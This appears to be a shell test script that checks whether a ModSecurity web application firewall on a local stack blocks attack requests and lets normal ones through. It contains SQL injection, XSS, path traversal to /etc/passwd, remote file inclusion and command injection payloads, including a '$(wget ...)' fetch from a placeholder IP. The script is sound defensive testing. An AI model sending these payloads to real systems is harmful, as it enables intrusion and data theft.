#!/bin/sh
# Verifies that the WAF blocks attacks and lets normal requests through (TSK-104).
# Prerequisite: the stack is up and healthy, with MODSEC_RULE_ENGINE=On.

BASE="https://127.0.0.1:${HTTPS_PORT:-8443}"

GREEN='\033[0;32m'
RED='\033[0;31m'
NC='\033[0m'

FAIL=0

pass() { printf "${GREEN}PASS${NC}: %s (%s)\n" "$1" "$2"; }
fail() { printf "${RED}FAIL${NC}: %s (got %s)\n" "$1" "$2"; FAIL=1; }

status() {
  curl -sk --max-time 10 -H "Host: localhost" -o /dev/null -w "%{http_code}" "$@"
}

# The WAF must answer 403.
blocked() {
  NAME=$1
  shift
  CODE=$(status "$@")
  if [ "$CODE" = "403" ]; then pass "$NAME" "$CODE"; else fail "$NAME" "$CODE"; fi
}

# Any answer from the application is fine, but not a 403, a 5xx or no answer.
allowed() {
  NAME=$1
  shift
  CODE=$(status "$@")
  case "$CODE" in
    403 | 000 | 5??) fail "$NAME" "$CODE" ;;
    *) pass "$NAME" "$CODE" ;;
  esac
}

# Sends the value URL-encoded in the query string.
query() {
  blocked "$1" -G "$BASE/api/health" --data-urlencode "q=$2"
}

echo "== SQL injection =="
query "tautology" "' OR '1'='1"
query "union select" "1 UNION SELECT username, password FROM users--"
blocked "in the login body" -X POST "$BASE/api/auth/login" \
  -H "Content-Type: application/json" \
  -d '{"email":"a@b.com'\'' OR 1=1--","password":"x"}'

echo ""
echo "== XSS =="
query "script tag" "<script>alert(1)</script>"
query "event handler" "<img src=x onerror=alert(1)>"

echo ""
echo "== Path traversal =="
query "in a parameter" "../../../../etc/passwd"
blocked "encoded in the path" --path-as-is "$BASE/api/..%2fetc%2fpasswd"

echo ""
echo "== Remote file inclusion =="
query "URL with an IP address" "http://203.0.113.10/shell.php?"
query "PHP wrapper" "php://filter/convert.base64-encode/resource=index.php"

echo ""
echo "== Command injection =="
query "command chaining" "; cat /etc/passwd"
query "command substitution" "\$(wget http://203.0.113.10/x.sh)"

echo ""
echo "== Normal requests =="
allowed "home page" "$BASE/"
allowed "health" "$BASE/api/health"
allowed "search with an apostrophe" -G "$BASE/api/health" --data-urlencode "q=l'atelier de Jean"
allowed "password with SQL-like symbols" -X POST "$BASE/api/auth/login" \
  -H "Content-Type: application/json" \
  -d '{"email":"nobody@example.com","password":"Abc\">1234!"}'

# CRS does not detect CSRF: a forged request looks like a normal one.
# The protection is in the application (SameSite=Lax cookie and CORS).
echo ""
echo "== CSRF (application protection, not the WAF) =="
HEADERS=$(curl -sk --max-time 10 -H "Host: localhost" -D - -o /dev/null -X OPTIONS "$BASE/api/users/me" \
  -H "Origin: https://evil.example" \
  -H "Access-Control-Request-Method: DELETE")
if [ -z "$HEADERS" ]; then
  fail "preflight from another origin" "no answer"
elif echo "$HEADERS" | grep -qiE '^access-control-allow-origin: *(\*|https://evil\.example)'; then
  fail "preflight from another origin" "origin allowed"
else
  pass "preflight from another origin" "origin not allowed"
fi

echo ""
if [ "$FAIL" = "0" ]; then
  printf "${GREEN}All good${NC}: attacks are blocked, normal requests pass.\n"
else
  printf "${RED}Something is wrong${NC}, see the FAIL lines above.\n"
  exit 1
fi
